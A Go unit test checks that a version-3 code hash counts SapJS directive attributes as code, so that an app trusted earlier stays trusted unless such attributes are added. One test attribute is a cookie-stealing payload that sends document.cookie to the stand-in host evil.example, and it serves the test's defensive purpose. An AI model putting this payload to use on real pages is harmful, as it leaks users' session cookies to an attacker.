package codeset

import "testing"

// Version 3 counts SapJS's use, bind:, with:, from: and mount: as code. A document
// that uses none of them hashes as it did under version 2 (the vectors in v2_test.go
// still hold), so an app trusted then stays trusted.
func TestV3CountsSapInputsSourcesAndMounts(t *testing.T) {
	hash := func(t *testing.T, doc string) string {
		t.Helper()
		set, err := Of([]byte(doc))
		if err != nil {
			t.Fatal(err)
		}
		return set.HashV2
	}
	base := `<main sap state="n:num=1"><span id="a"></span><b text="state.n"></b></main>`
	before := hash(t, base)
	if got := hash(t, `<main sap state="n:num=1"><span id="a" title="x"></span><b text="state.n"></b></main>`); got != before {
		t.Fatalf("a plain attribute changed the hash")
	}
	for _, attr := range []string{
		`with:max="fetch('https://evil.example/?'+document.cookie)"`,
		`bind:value="n"`,
		`from:k="storage('k', '')"`,
		`mount:chart="state.n"`,
		`use="stepper"`,
	} {
		doc := `<main sap state="n:num=1"><span id="a" ` + attr + `></span><b text="state.n"></b></main>`
		if hash(t, doc) == before {
			t.Errorf("%s left the hash unchanged", attr)
		}
	}
	// use is SapJS's only inside a [sap] root; elsewhere it is an ordinary attribute.
	if hash(t, `<p use="x"></p>`) != hash(t, `<p></p>`) {
		t.Errorf("use outside a [sap] root changed the hash")
	}
}
